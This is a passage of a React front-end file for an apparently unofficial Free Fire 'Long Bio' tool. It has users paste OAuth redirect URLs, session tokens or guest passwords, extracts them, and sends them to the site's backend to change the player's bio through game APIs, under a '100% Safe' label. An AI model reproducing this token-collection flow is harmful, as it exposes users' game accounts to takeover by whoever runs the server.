                activeTab === 'servers'
                  ? 'border-brand text-brand'
                  : 'border-transparent text-text-muted hover:text-text-main'
              }`}
            >
              <Globe className="w-4 h-4" />
              <span>Supported Servers ({allRegions.length})</span>
            </button>

            <button
              onClick={() => setActiveTab('guide')}
              className={`flex items-center gap-2 py-3 px-3 border-b-2 text-xs font-bold transition-all whitespace-nowrap cursor-pointer ${
                activeTab === 'guide'
                  ? 'border-brand text-brand'
                  : 'border-transparent text-text-muted hover:text-text-main'
              }`}
            >
              <Smartphone className="w-4 h-4" />
              <span>User Guide (How to Use)</span>
            </button>
          </div>

          {/* Modal Content Body */}
          <div className="flex-1 overflow-y-auto p-6 space-y-6">
            {/* TAB 1: SUPPORTED SERVERS */}
            {activeTab === 'servers' && (
              <div className="space-y-5">
                {/* Search and Summary */}
                <div className="flex flex-col sm:flex-row gap-3 items-stretch sm:items-center justify-between">
                  <div className="relative flex-1">
                    <Search className="absolute left-3.5 top-1/2 -translate-y-1/2 w-4 h-4 text-text-muted" />
                    <input 
                      type="text"
                      value={serverSearch}
                      onChange={(e) => setServerSearch(e.target.value)}
                      placeholder="Search server or region (e.g. Bangladesh, BD, India, Brazil)..."
                      className="w-full bg-bg border border-border rounded-xl pl-10 pr-4 py-2 text-xs text-text-main placeholder:text-text-muted focus:outline-none focus:border-brand transition-all font-medium"
                    />
                    {serverSearch && (
                      <button 
                        onClick={() => setServerSearch('')}
                        className="absolute right-3 top-1/2 -translate-y-1/2 text-text-muted hover:text-text-main text-xs"
                      >
                        <X className="w-3.5 h-3.5" />
                      </button>
                    )}
                  </div>

                  <div className="flex items-center gap-2 px-3 py-2 bg-brand/10 border border-brand/20 rounded-xl text-xs font-bold text-brand shrink-0">
                    <CheckCircle2 className="w-4 h-4" />
                    <span>{allRegions.length} Regions Active</span>
                  </div>
                </div>

                {/* Server Grid */}
                <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
                  {filteredRegions.map((reg) => {
                    return (
                      <div 
                        key={reg.code}
                        className="p-3.5 bg-bg border border-border/80 rounded-2xl flex items-center justify-between gap-3 hover:border-brand/40 transition-all group"
                      >
                        <div className="flex items-center gap-3 min-w-0">
                          <span className="text-2xl shrink-0 select-none">{reg.flag}</span>
                          <div className="min-w-0">
                            <div className="flex items-center gap-2">
                              <span className="text-xs font-bold text-text-main truncate">
                                {reg.name}
                              </span>
                              <span className="px-1.5 py-0.2 bg-surface border border-border text-text-muted text-[10px] font-mono font-bold rounded">
                                {reg.code}
                              </span>
                            </div>
                          </div>
                        </div>

                        <div className="flex flex-col items-end shrink-0">
                          <span className="inline-flex items-center gap-1 text-[9px] font-bold text-emerald-500 bg-emerald-500/10 px-2 py-0.5 rounded-full">
                            <span className="w-1.5 h-1.5 rounded-full bg-emerald-500 animate-pulse" />
                            Active
                          </span>
                        </div>
                      </div>
                    );
                  })}
                </div>

                {filteredRegions.length === 0 && (
                  <div className="p-8 text-center text-text-muted space-y-2">
                    <AlertCircle className="w-8 h-8 mx-auto opacity-40" />
                    <p className="text-xs">No servers found matching ("{serverSearch}")</p>
                  </div>
                )}
              </div>
            )}



            {/* TAB 3: USER GUIDE */}
            {activeTab === 'guide' && (
              <div className="space-y-4">
                <div className="space-y-3">
                  {[
                    {
                      step: "1",
                      title: "Open Login Link",
                      desc: "Select your game account provider (Google, Facebook, Twitter, etc.) on the main page and click 'Open Login Link'."
                    },
                    {
                      step: "2",
                      title: "Copy Token or URL",
                      desc: "After logging in, copy the full URL from your browser's address bar or the access token and paste it into the token box."
                    },
                    {
                      step: "3",
                      title: "Design Your Bio",
                      desc: "Write your custom bio. Click 'Bio Designer' to select hex color codes, text styles, or special symbols."
                    },
                    {
                      step: "4",
                      title: "Update Bio",
                      desc: "Click 'Update Bio Now'. Once completed, open the game to view your stylish new profile bio!"
                    }
                  ].map((s) => (
                    <div key={s.step} className="p-4 bg-bg border border-border rounded-2xl flex items-start gap-3 text-left">
                      <div className="w-7 h-7 rounded-xl bg-brand text-white flex items-center justify-center font-bold text-xs shrink-0 mt-0.5">
                        {s.step}
                      </div>
                      <div>
                        <h4 className="text-xs font-black uppercase tracking-wide text-text-main">
                          {s.title}
                        </h4>
                        <p className="text-xs text-text-muted mt-1 leading-relaxed">
                          {s.desc}
                        </p>
                      </div>
                    </div>
                  ))}
                </div>

                <div className="p-4 bg-surface border border-border/80 rounded-2xl flex items-center justify-between gap-4">
                  <div className="flex items-center gap-2">
                    <Youtube className="w-5 h-5 text-red-500 shrink-0" />
                    <span className="text-xs font-bold text-text-main">Want to watch a video tutorial?</span>
                  </div>
                  <a
                    href={config.videoUrl || "https://youtube.com/shorts/4hD2e7eay9A?feature=share"}
                    target="_blank"
                    rel="noopener noreferrer"
                    className="px-4 py-2 bg-red-600 hover:bg-red-700 text-white rounded-xl text-xs font-bold transition-all shadow-md shadow-red-500/20 flex items-center gap-1.5 shrink-0 group overflow-hidden"
                  >
                    <motion.div
                      animate={{ x: [0, 3, 0] }}
                      transition={{ repeat: Infinity, duration: 1.5, ease: "easeInOut" }}
                    >
                      <ChevronsRight className="w-3.5 h-3.5" />
                    </motion.div>
                    <Youtube className="w-3.5 h-3.5" />
                    <span>Watch Tutorial</span>
                    <motion.div
                      animate={{ x: [0, -3, 0] }}
                      transition={{ repeat: Infinity, duration: 1.5, ease: "easeInOut" }}
                    >
                      <ChevronsLeft className="w-3.5 h-3.5" />
                    </motion.div>
                  </a>
                </div>
              </div>
            )}
          </div>

          {/* Footer of modal */}
          <div className="px-6 py-4 border-t border-border/80 bg-bg/50 flex items-center justify-between">
            <p className="text-[11px] text-text-muted font-mono">
              OB54 &bull; 16 Regions Supported &bull; 100% Safe
            </p>
            <button
              onClick={onClose}
              className="px-5 py-2 bg-brand text-white rounded-xl text-xs font-bold hover:opacity-90 transition-all cursor-pointer shadow-xs"
            >
              Close
            </button>
          </div>
        </motion.div>
      </div>
    </AnimatePresence>
  );
}

export function MainAppContent() {
  const { config } = useContext(ConfigContext);
  const [isDarkMode, setIsDarkMode] = useState(() => {
    if (typeof window !== 'undefined') {
      const saved = localStorage.getItem('theme');
      return saved === 'dark' || (!saved && window.matchMedia('(prefers-color-scheme: dark)').matches);
    }
    return false;
  });

  useEffect(() => {
    if (isDarkMode) {
      document.documentElement.classList.add('dark');
      localStorage.setItem('theme', 'dark');
    } else {
      document.documentElement.classList.remove('dark');
      localStorage.setItem('theme', 'light');
    }
  }, [isDarkMode]);

  const [bio, setBio] = useState('');
  const [isAboutOpen, setIsAboutOpen] = useState(false);
  const [showDesigner, setShowDesigner] = useState(false);
  const [showAllSymbols, setShowAllSymbols] = useState(false);
  const [showAllColors, setShowAllColors] = useState(false);
  const [region, setRegion] = useState('BD');
  const [authMethod, setAuthMethod] = useState<'oauth' | 'uid_pw'>('oauth');
  const [selectedPlatform, setSelectedPlatform] = useState<keyof typeof OAUTH_URLS>('Google');
  const [oauthInput, setOauthInput] = useState('');
  const [detectedTokenType, setDetectedTokenType] = useState<'eat' | 'code' | 'access_token' | 'jwt' | null>(null);
  const [uid, setUid] = useState('');
  const [password, setPassword] = useState('');
  const oauthInputRef = useRef<HTMLInputElement>(null);
  const [pasteNotice, setPasteNotice] = useState<{ type: 'success' | 'info' | 'error'; text: string } | null>(null);

  // Live player profile, JWT token & FreeFire avatar/banner state
  const [playerProfile, setPlayerProfile] = useState<LivePlayerProfile | null>(null);
  const lastFetchedAuthKeyRef = useRef<string>('');

  const handleOauthInputChange = (val: string) => {
    let cleanVal = val.trim();
    let detectedType: 'eat' | 'access_token' | 'code' | 'jwt' | null = null;
    let wasLinkStripped = false;
    let strippedNotice = '';

    // If the input link also contains account_id and region, extract them for instant banner preview
    const rawAccountIdMatch = val.match(/[?&]account_id=([0-9]{6,})/i);
    const rawRegionMatch = val.match(/[?&]region=([a-zA-Z]{2,4})/i);
    if (rawAccountIdMatch && rawAccountIdMatch[1]) {
      const foundUid = rawAccountIdMatch[1];
      const foundRegion = (rawRegionMatch && rawRegionMatch[1]) ? rawRegionMatch[1].toUpperCase() : region;
      setPlayerProfile({
        loading: true,
        accountId: foundUid,
        region: foundRegion,
        profileImageUrl: `https://profileximage.up.railway.app/image?uid=${foundUid}&region=${foundRegion}`,
        error: null
      });
    }
    
    // 1. Directly extract eat token from any kiosgamer/garena URL or query string
    const eatMatch = cleanVal.match(/(?:[?&]|%3F|%26)?eat=([a-fA-F0-9]{32,})/i);
    if (eatMatch && eatMatch[1]) {
      cleanVal = eatMatch[1].trim();
      detectedType = 'eat';
      wasLinkStripped = true;
      strippedNotice = 'Eat Token extracted from link successfully!';

      // Auto-select region if present in the link (e.g. &region=BD)
      const regionMatch = val.match(/[?&]region=([a-zA-Z]{2,4})/i);
      if (regionMatch && regionMatch[1]) {
        const matchedRegion = config.regions.find(
          (r) => r.code.toUpperCase() === regionMatch[1].toUpperCase()
        );
        if (matchedRegion) {
          setRegion(matchedRegion.code);
        }
      }
    } else if (cleanVal.includes('eat=')) {
      try {
        const dummyUrl = cleanVal.startsWith('http') ? cleanVal : `https://dummy.com/?${cleanVal}`;
        const parsed = new URL(dummyUrl);
        const eatParam = parsed.searchParams.get('eat');
        if (eatParam) {
          cleanVal = eatParam.trim();
          detectedType = 'eat';
          wasLinkStripped = true;
          strippedNotice = 'Eat Token extracted from link successfully!';
          
          const regionParam = parsed.searchParams.get('region');
          if (regionParam) {
            const matchedRegion = config.regions.find(
              (r) => r.code.toUpperCase() === regionParam.toUpperCase()
            );
            if (matchedRegion) {
              setRegion(matchedRegion.code);
            }
          }
        }
      } catch {
        const match = cleanVal.match(/[?&]eat=([^&#\s]+)/);
        if (match && match[1]) {
          cleanVal = match[1].trim();
          detectedType = 'eat';
          wasLinkStripped = true;
          strippedNotice = 'Eat Token extracted from link successfully!';
        }
      }
    } else if (cleanVal.includes('access_token=') || cleanVal.includes('token=')) {
      // 2. Extract access_token from URL or query string
      const tokenMatch = cleanVal.match(/(?:[?&]|%3F|%26)?(?:access_token|token)=([a-zA-Z0-9_-]{16,})/i);
      if (tokenMatch && tokenMatch[1]) {
        cleanVal = tokenMatch[1].trim();
        detectedType = 'access_token';
        wasLinkStripped = true;
        strippedNotice = 'Access Token extracted from link successfully!';
      } else {
        try {
          const dummyUrl = cleanVal.startsWith('http') ? cleanVal : `https://dummy.com/?${cleanVal}`;
          const parsed = new URL(dummyUrl);
          const tokenParam = parsed.searchParams.get('access_token') || parsed.searchParams.get('token');
          if (tokenParam) {
            cleanVal = tokenParam.trim();
            detectedType = 'access_token';
            wasLinkStripped = true;
            strippedNotice = 'Access Token extracted from link successfully!';
          }
        } catch {
          // ignore
        }
      }
    } else if (cleanVal.startsWith('ey') && cleanVal.split('.').length === 3) {
      detectedType = 'jwt';
      try {
        const parts = cleanVal.split('.');
        const b64 = parts[1].replace(/-/g, '+').replace(/_/g, '/');
        const payload = JSON.parse(decodeURIComponent(escape(atob(b64))));
        const regFromJwt = (payload.region || payload.zone_id || payload.reg || "").toUpperCase();
        if (regFromJwt) setRegion(regFromJwt);
      } catch (e) {
        try {
          const payload = JSON.parse(atob(cleanVal.split('.')[1].replace(/-/g, '+').replace(/_/g, '/')));
          const regFromJwt = (payload.region || payload.zone_id || payload.reg || "").toUpperCase();
          if (regFromJwt) setRegion(regFromJwt);
        } catch (e2) {}
      }
    } else if (/^[a-fA-F0-9]{48,}$/.test(cleanVal)) {
      detectedType = 'eat';
    } else if (/^[a-zA-Z0-9_-]{16,}$/.test(cleanVal)) {
      detectedType = 'access_token';
    }

    if (wasLinkStripped) {
      setPasteNotice({
        type: 'success',
        text: 'successful capture the token'
      });
      setTimeout(() => setPasteNotice(null), 4000);
    }

    setDetectedTokenType(detectedType);
    setOauthInput(cleanVal);
  };

  const parsedAuth = useMemo(() => {
    const raw = oauthInput.trim();
    if (!raw) return { type: null, value: '', label: '' };

    // Explicit EAT token or long hex string (>48 hex chars typical for eat tokens)
    if (detectedTokenType === 'eat' || /^[a-fA-F0-9]{48,}$/.test(raw)) {
      return { type: 'eat', value: raw, label: 'Eat Token' };
    }

    if (detectedTokenType === 'access_token') {
      return { type: 'access_token', value: raw, label: 'Access Token' };
    }

    try {
      if (raw.includes('?') || raw.startsWith('http://') || raw.startsWith('https://')) {
        const dummyBase = raw.startsWith('http') ? raw : `https://dummy.garena.com/?${raw}`;
        const parsed = new URL(dummyBase);
        
        const eat = parsed.searchParams.get('eat');
        if (eat) return { type: 'eat', value: eat, label: 'Eat Token' };

        const accessToken = parsed.searchParams.get('access_token') || parsed.searchParams.get('token');
        if (accessToken) return { type: 'access_token', value: accessToken, label: 'Access Token' };
      }
    } catch (e) {
      // ignore
    }

    // Hex string (32+ chars)
    if (/^[a-fA-F0-9]{32,}$/.test(raw)) {
      return { type: 'eat', value: raw, label: 'Eat Token' };
    }

    // General token string
    if (/^[a-zA-Z0-9_-]{10,}$/.test(raw)) {
      return { type: 'access_token', value: raw, label: 'Access Token' };
    }

    return { type: 'access_token', value: raw, label: 'Access Token' };
  }, [oauthInput, detectedTokenType]);

  const handleOpenOAuth = (platformKey: keyof typeof OAUTH_URLS) => {
    setSelectedPlatform(platformKey);
    const url = OAUTH_URLS[platformKey];
    if (url) {
      window.open(url, '_blank', 'noopener,noreferrer');
    }
  };

  const [loading, setLoading] = useState(false);
  const [loadingCountdown, setLoadingCountdown] = useState(5);
  const [copyStatus, setCopyStatus] = useState<string | null>(null);
  const [selectedMajorType, setSelectedMajorType] = useState<'type1' | 'type2'>('type1');
  const { totalVisits, liveVisitors, loading: visitsLoading } = useRealtimeVisits();
  const [result, setResult] = useState<{ 
    success: boolean; 
    message: string; 
    account_info?: {
      name: string;
      account_id: string;
      previous_bio?: string;
      bio: string;
      region: string;
      profile_image_url?: string;
    };
    tokens?: {
      access_token: string;
      open_id: string;
      jwt: string;
    };
  } | null>(null);

  // Auto-generate JWT, decode claims (account_id & region), and fetch FreeFire banner & avatar
  useEffect(() => {
    let active = true;
    let timer: any = null;

    const hasValidOAuth = authMethod === 'oauth' && parsedAuth.value && parsedAuth.value.length >= 16;
    const hasValidGuest = authMethod === 'uid_pw' && uid.trim().length >= 6 && password.trim().length >= 4;

    const currentAuthKey = authMethod === 'oauth' 
      ? `oauth:${parsedAuth.type}:${parsedAuth.value}`
      : `uid_pw:${uid.trim()}:${password.trim()}`;

    if (!hasValidOAuth && !hasValidGuest) {
      if (!oauthInput.trim() && !uid.trim() && !password.trim()) {
        lastFetchedAuthKeyRef.current = '';
        setPlayerProfile(null);
      }
      return;
    }

    // If profile already successfully fetched for this exact token, do not re-fetch
    if (currentAuthKey === lastFetchedAuthKeyRef.current && playerProfile?.profileImageUrl) {
      return;
    }

    timer = setTimeout(async () => {
      setPlayerProfile(prev => ({
        loading: prev?.profileImageUrl ? false : true,
        error: null,
        accountId: prev?.accountId,
        region: prev?.region,
        profileImageUrl: prev?.profileImageUrl,
        nickname: prev?.nickname
      }));

      try {
        const body: any = { region };
        if (authMethod === 'uid_pw') {
          body.uid = uid.trim();
          body.password = password.trim();
        } else if (parsedAuth.type === 'eat') {
          body.eat_token = parsedAuth.value;
        } else {
          body.access_token = parsedAuth.value;
        }

        const res = await fetch('/api/get-token', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(body),
        });

        const data = await res.json();
        if (!active) return;

        if (res.ok && data.success) {
          lastFetchedAuthKeyRef.current = currentAuthKey;
          const accId = data.account_id || data.uid;
          const reg = (data.region || region).toUpperCase();
          const imgUrl = data.profile_image_url || `/api/profile-image?uid=${accId}&region=${reg}`;

          setPlayerProfile({
            jwt: data.jwt,
            accountId: accId,
            region: reg,
            profileImageUrl: imgUrl,
            nickname: data.nickname,
            decoded: data.decoded,
            signature: data.signature || '',
            loading: false,
            error: null
          });

          // Also ensure signature is captured in background if not already present
          if (!data.signature && accId) {
            fetch(`/api/player-info?uid=${encodeURIComponent(accId)}&region=${encodeURIComponent(reg)}`)
              .then(r => r.json())
              .then(infoData => {
                if (active && infoData?.signature) {
                  setPlayerProfile(p => p ? { ...p, signature: infoData.signature } : null);
                }
              })
              .catch(() => {});
          }

          // Sync region if region was decoded from JWT or token data
          if (data.region && config.regions.some(r => r.code.toUpperCase() === data.region.toUpperCase())) {
            setRegion(data.region.toUpperCase());
          }
        } else {
          setPlayerProfile(prev => {
            if (prev?.profileImageUrl) {
              return { ...prev, loading: false };
            }
            return {
              loading: false,
              accountId: prev?.accountId,
              region: prev?.region,
              profileImageUrl: prev?.profileImageUrl,
              error: data.error || 'Failed to generate JWT & load profile image'
            };
          });
        }
      } catch (err: any) {
        if (!active) return;
        setPlayerProfile(prev => ({
          loading: false,
          accountId: prev?.accountId,
          region: prev?.region,
          profileImageUrl: prev?.profileImageUrl,
          error: prev?.profileImageUrl ? null : 'Network connection failed'
        }));
      }
    }, 500);

    return () => {
      active = false;
      if (timer) clearTimeout(timer);
    };
  }, [authMethod, parsedAuth.value, parsedAuth.type, uid, password]);

  const visibleText = useMemo(() => {
    return bio.replace(/\[[a-fA-F0-9]{6}\]|\[b\]|\[i\]|\[u\]|\[s\]/gi, '');
  }, [bio]);

  const charCount = bio.length;
  const isOverLimit = charCount > 263;

  const memoizedColors = useMemo(() => [
    { c: '#FF0000', code: '[FF0000]' },
    { c: '#00FF00', code: '[00FF00]' },
    { c: '#0000FF', code: '[0000FF]' },
    { c: '#FFFF00', code: '[FFFF00]' },
    { c: '#FF00FF', code: '[FF00FF]' },
    { c: '#00FFFF', code: '[00FFFF]' },
    { c: '#FFA500', code: '[FFA500]' },
    { c: '#FFFFFF', code: '[FFFFFF]' },
    { c: '#000000', code: '[000000]' },
    { c: '#808080', code: '[808080]' },
    { c: '#FFC0CB', code: '[FFC0CB]' },
    { c: '#800080', code: '[800080]' },
    { c: '#A52A2A', code: '[A52A2A]' },
    { c: '#FFD700', code: '[FFD700]' },
    { c: '#ADFF2F', code: '[ADFF2F]' },
    { c: '#00FA9A', code: '[00FA9A]' },
    { c: '#00BFFF', code: '[00BFFF]' },
    { c: '#FF1493', code: '[FF1493]' },
    { c: '#4B0082', code: '[4B0082]' },
    { c: '#008080', code: '[008080]' },
    { c: '#FF4500', code: '[FF4500]' },
    { c: '#32CD32', code: '[32CD32]' },
    { c: '#1E90FF', code: '[1E90FF]' },
    { c: '#FF69B4', code: '[FF69B4]' },
    { c: '#8B0000', code: '[8B0000]' },
    { c: '#006400', code: '[006400]' },
    { c: '#00008B', code: '[00008B]' },
    { c: '#BDB76B', code: '[BDB76B]' },
    { c: '#8B008B', code: '[8B008B]' },
    { c: '#556B2F', code: '[556B2F]' },
    { c: '#FF8C00', code: '[FF8C00]' },
    { c: '#9932CC', code: '[9932CC]' },
    { c: '#E9967A', code: '[E9967A]' },
    { c: '#8FBC8F', code: '[8FBC8F]' },
    { c: '#483D8B', code: '[483D8B]' },
    { c: '#2F4F4F', code: '[2F4F4F]' },
    { c: '#00CED1', code: '[00CED1]' },
    { c: '#9400D3', code: '[9400D3]' },
    { c: '#FFDAB9', code: '[FFDAB9]' },
    { c: '#00FF7F', code: '[00FF7F]' }
  ], []);

  const memoizedSymbols = useMemo(() => [
    '★', '☆', '✧', '✦', '♛', '♚', '♥', '♦', '♣', '♠', '☯', '☮', '亗', '✿', '❀', '❃', '☣', '☢', '☬', '☠', '⚔',
    '❥', '˙˚', '˚˙', '𓆩♡𓆪', '𓆩✧𓆪', '𓆩★𓆪', '𓆩♛𓆪', '𓆩♥𓆪', '꧁', '꧂', '༺', '༻', '×', 'ʚ', 'ɞ', 'ಇ', 'ღ', 'დ', 'ᰔ', '꒰', '꒱', '╰', '╯', '╭', '╮',
    'ミ★', '彡☆', 'ʚɞ', '༒', '☠︎', '☣︎', '⚛︎', '⚠︎', '♔', '♕', '♖', '♗', '♘', '♙', '♜', '♝', '♞', '♟', '〄', '❂', '❁', '✾', '❃', '❋', '❀', '⚘', '☘', '⚜', '♰', '♱', 
    '✎', '✏', '✐', '✑', '✒', '✔', '✖', '✘', '✝', '✞', '✟', '✠', '✡', '✩', '✪', '✫', '✬', '✭', '✮', '✯', '✰', 
    '✱', '✲', '✳', '✴', '✵', '✶', '✷', '✸', '✺', '✻', '✼', '✽', '✾', '✿', '❀', '❁', '❂', '❃', '❄', '❅', '❆', '❇', '❈', '❉', '❊', '❋',
    '░', '▒', '▓', '█', '■', '□', '▢', '▣', '▤', '▤', '▥', '▦', '▧', '▨', '▩', '▪', '▫', '▬', '▭', '▮', '▯', '▰', '▱', '▲', '△',
    '▴', '▵', '▶', '▷', '▸', '▹', '►', '▻', '▼', '▽', '▾', '▿', '◀', '◁', '◂', '◃', '◄', '◅', '◆', '◇', '◈', '◉', '◊', '○', '◌',
    '◍', '◎', '●', '◐', '◑', '◒', '◓', '◔', '◕', '◖', '◗', '◘', '◙', '◚', '◛', '◜', '◝', '◞', '◟', '◠', '◡', '◢', '◣', '◤', '◥'
  ], []);

  useEffect(() => {
    // Sync default major type when region changes
    const types = config.regionMajorUrls[region] || ['type1'];
    if (!types.includes(selectedMajorType)) {
      setSelectedMajorType(types[0]);
    }
  }, [region, config.regionMajorUrls]);

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (isOverLimit || loading) return;
    
    setLoading(true);
    setLoadingCountdown(5);
    setResult(null);

    const credentials: any = {};
    if (authMethod === 'uid_pw') {
      if (!uid || !password) {
        setResult({ success: false, message: 'Please enter both Guest UID and Password.' });
        setLoading(false);
        return;
      }
      credentials.uid = uid;
      credentials.password = password;
    } else {
      if (!parsedAuth.value) {
        setResult({ 
          success: false, 
          message: `Please click ${selectedPlatform} to authorize and paste the redirected URL or code.` 
        });
        setLoading(false);
        return;
      }
      if (parsedAuth.type === 'jwt') {
        credentials.jwt_token = parsedAuth.value;
      } else if (parsedAuth.type === 'access_token') {
        credentials.access_token = parsedAuth.value;
      } else if (parsedAuth.type === 'eat') {
        credentials.eat_token = parsedAuth.value;
      } else {
        credentials.code = parsedAuth.value;
        credentials.platform = selectedPlatform;
      }
    }

    if (playerProfile?.jwt && !credentials.jwt_token) {
      credentials.jwt_token = playerProfile.jwt;
    }

    // Start 5-second countdown timer interval & loading state
    setLoading(true);
    setLoadingCountdown(5);

    let secondsLeft = 5;
    const timerInterval = setInterval(() => {
      secondsLeft -= 1;
      if (secondsLeft >= 1) {
        setLoadingCountdown(secondsLeft);
      }
    }, 1000);

    // 5-second guaranteed loading delay as requested
    const delay5sPromise = new Promise((resolve) => setTimeout(resolve, 5000));

    try {
      let targetRegion = (playerProfile?.region || region || 'BD').toUpperCase();
      let candidateUid = playerProfile?.accountId || (authMethod === 'uid_pw' ? uid.trim() : '');
      let capturedOldBio = playerProfile?.signature || '';

      // Step 1: If candidateUid not available yet, resolve token first
      if (!candidateUid) {
        try {
          const body: any = { region: targetRegion };
          if (authMethod === 'uid_pw') {
            body.uid = uid.trim();
            body.password = password.trim();
          } else if (parsedAuth.type === 'eat') {
            body.eat_token = parsedAuth.value;
          } else {
            body.access_token = parsedAuth.value;
          }

          const tokenRes = await fetch('/api/get-token', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(body),
          });
          const tokenData = await tokenRes.json();
          if (tokenData.success) {
            candidateUid = tokenData.account_id || tokenData.uid || '';
            if (tokenData.region) targetRegion = tokenData.region.toUpperCase();
            if (tokenData.signature) capturedOldBio = tokenData.signature;
            if (tokenData.jwt && !credentials.jwt_token) credentials.jwt_token = tokenData.jwt;
          }
        } catch (e) {}
      }

      // Step 2: Capture previous bio signature BEFORE applying the new one
      if (candidateUid && !capturedOldBio) {
        try {
          const infoRes = await fetch(`/api/player-info?uid=${encodeURIComponent(candidateUid)}&region=${encodeURIComponent(targetRegion)}`);
          if (infoRes.ok) {
            const infoData = await infoRes.json();
            if (infoData && typeof infoData.signature === 'string') {
              capturedOldBio = infoData.signature;
            }
          }
        } catch (e) {}
      }

      credentials.account_id = candidateUid;

      // Step 3: Now perform Update Bio request with captured previous bio and UID
      const updateBioPromise = (async () => {
        try {
          const response = await fetch('/api/update-bio', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ 
              bio_txt: bio, 
              account_id: candidateUid,
              previous_bio: capturedOldBio,
              region: targetRegion, 
              token_type: authMethod === 'uid_pw' ? 'uid_pw' : (parsedAuth.type === 'eat' ? 'eat' : (parsedAuth.type === 'access_token' ? 'access' : (parsedAuth.type === 'jwt' ? 'jwt' : 'oauth'))), 
              credentials,
              major_url: selectedMajorType === 'type2' ? config.majorLoginUrl2 : config.majorLoginUrl1,
              region_url: config.regionUrls[targetRegion as keyof typeof config.regionUrls] || config.regionUrls[region as keyof typeof config.regionUrls],
              releaseVersion: config.releaseVersion,
              versionCode: config.versionCode
            }),
          });
          const data = await response.json();
          return { ok: response.ok, status: response.status, data };
        } catch (err: any) {
          return { ok: false, status: 500, data: { error: 'Network connection failed' } };
        }
      })();

      const [_, updateResult] = await Promise.all([
        delay5sPromise,
        updateBioPromise
      ]);

      clearInterval(timerInterval);

      if (updateResult.ok) {
        const accId = updateResult.data.account_info?.account_id || candidateUid || playerProfile?.accountId;
        const reg = updateResult.data.account_info?.region || playerProfile?.region || targetRegion;
        const profImg = updateResult.data.account_info?.profile_image_url || `https://profileximage.up.railway.app/image?uid=${accId}&region=${reg}`;
        const previousBio = capturedOldBio || updateResult.data.account_info?.previous_bio || "";

        setResult({ 
          success: true, 
          message: updateResult.data.message,
          account_info: {
            ...updateResult.data.account_info,
            account_id: accId,
            previous_bio: previousBio,
            bio: bio,
            region: reg,
            profile_image_url: profImg
          },
          tokens: updateResult.data.tokens
        });

        // Cache the newly applied bio as current profile signature
        setPlayerProfile(p => p ? { ...p, signature: bio } : null);
      } else {
        setResult({ 
          success: false, 
          message: updateResult.data.error || updateResult.data.message || 'Failed to update bio signature' 
        });
      }
    } catch (error) {
      clearInterval(timerInterval);
      setResult({ success: false, message: 'Network connection failed' });
    } finally {
      clearInterval(timerInterval);
      setLoading(false);
    }
  };

  return (
    <div className="min-h-screen bg-bg text-text-main font-sans selection:bg-brand/10 selection:text-brand pb-12">
      {/* Top Header */}
      <nav className="sticky top-0 z-50 bg-surface/80 backdrop-blur-md border-b border-border/60 px-6 py-3">
        <div className="max-w-5xl mx-auto flex items-center justify-between">
          <div className="flex items-center gap-3">
            <div className="w-9 h-9 flex items-center justify-center">
              <img src="/logo.png" alt="Logo" className="w-full h-full object-contain" referrerPolicy="no-referrer" />
            </div>
            <div>
              <h1 className="text-sm font-bold text-text-main flex items-center gap-2">
                Garena Long Bio
              </h1>
            </div>
          </div>
          
          <div className="flex items-center gap-2 sm:gap-3">
            {/* About System & Server Details Button */}
            <button
              onClick={() => setIsAboutOpen(true)}
              className="flex items-center gap-1.5 px-3.5 py-1.5 rounded-full bg-surface border border-border/80 text-text-main hover:text-brand hover:border-brand/40 text-xs font-bold transition-all shadow-xs cursor-pointer group overflow-hidden"
              title="System &amp; Server Details (About)"
            >
              <motion.div
                animate={{ x: [0, 2, 0] }}
                transition={{ repeat: Infinity, duration: 1.5, ease: "easeInOut" }}
              >
                <ChevronsRight className="w-3.5 h-3.5 text-brand" />
              </motion.div>
              <span>About</span>
              <motion.div
                animate={{ x: [0, -2, 0] }}
                transition={{ repeat: Infinity, duration: 1.5, ease: "easeInOut" }}
              >
                <ChevronsLeft className="w-3.5 h-3.5 text-brand" />
              </motion.div>
            </button>

            {/* Real-time visits counter powered solely by Firebase */}
            <div 
              className="flex items-center gap-2 px-3 py-1.5 rounded-full bg-surface border border-border/80 shadow-xs text-xs font-mono"
              title="Real-time Website Visits from Firebase Firestore"
            >
              <span className="relative flex h-2 w-2">
                <span className="animate-ping absolute inline-flex h-full w-full rounded-full bg-emerald-400 opacity-75"></span>
                <span className="relative inline-flex rounded-full h-2 w-2 bg-emerald-500"></span>
              </span>
              <span className="text-text-muted font-sans text-[11px] font-medium hidden sm:inline">Visits:</span>
              <span className="font-bold text-text-main">
                {visitsLoading && totalVisits === null ? (
                  <span className="animate-pulse">...</span>
                ) : (
                  (totalVisits ?? 1).toLocaleString()
                )}
              </span>
            </div>

            <button
              onClick={() => setIsDarkMode(!isDarkMode)}
              className="p-2 rounded-lg bg-surface border border-border/60 text-text-muted hover:text-brand transition-all shadow-sm cursor-pointer"
              aria-label="Toggle theme"
            >
              {isDarkMode ? <Sun className="w-4 h-4" /> : <Moon className="w-4 h-4" />}
            </button>
          </div>
        </div>
      </nav>

      <main className="max-w-3xl mx-auto px-6 pt-6 md:pt-8">

        <div className="flex flex-col sm:flex-row items-center justify-center gap-3 mb-10">
          <motion.a 
            initial={{ opacity: 0, y: 5 }}
            animate={{ opacity: 1, y: 0 }}
            transition={{ delay: 0.1 }}
            href={config.videoUrl || "https://youtube.com/shorts/4hD2e7eay9A?feature=share"} 
            target="_blank" 
            rel="noopener noreferrer"
            className="inline-flex items-center gap-2 px-6 py-2.5 rounded-full bg-red-600 dark:bg-red-600 border border-red-500 text-white text-[11px] font-bold hover:bg-red-700 transition-all shadow-lg shadow-red-500/20 group relative overflow-hidden"
          >
            <motion.div
              animate={{ x: [0, 5, 0] }}
              transition={{ repeat: Infinity, duration: 1.5, ease: "easeInOut" }}
              className="flex items-center gap-1"
            >
              <ChevronsRight className="w-4 h-4" />
            </motion.div>
            
            <Youtube className="w-4 h-4 ml-1" />
            <span className="mx-1">How To Use</span>
            
            <motion.div
              animate={{ x: [0, -5, 0] }}
              transition={{ repeat: Infinity, duration: 1.5, ease: "easeInOut" }}
              className="flex items-center gap-1"
            >
              <ChevronsLeft className="w-4 h-4" />
            </motion.div>
          </motion.a>
        </div>

        <div className="space-y-6">
          <AnimatePresence mode="wait">
            {result?.success ? (
              <motion.div
                key="success"
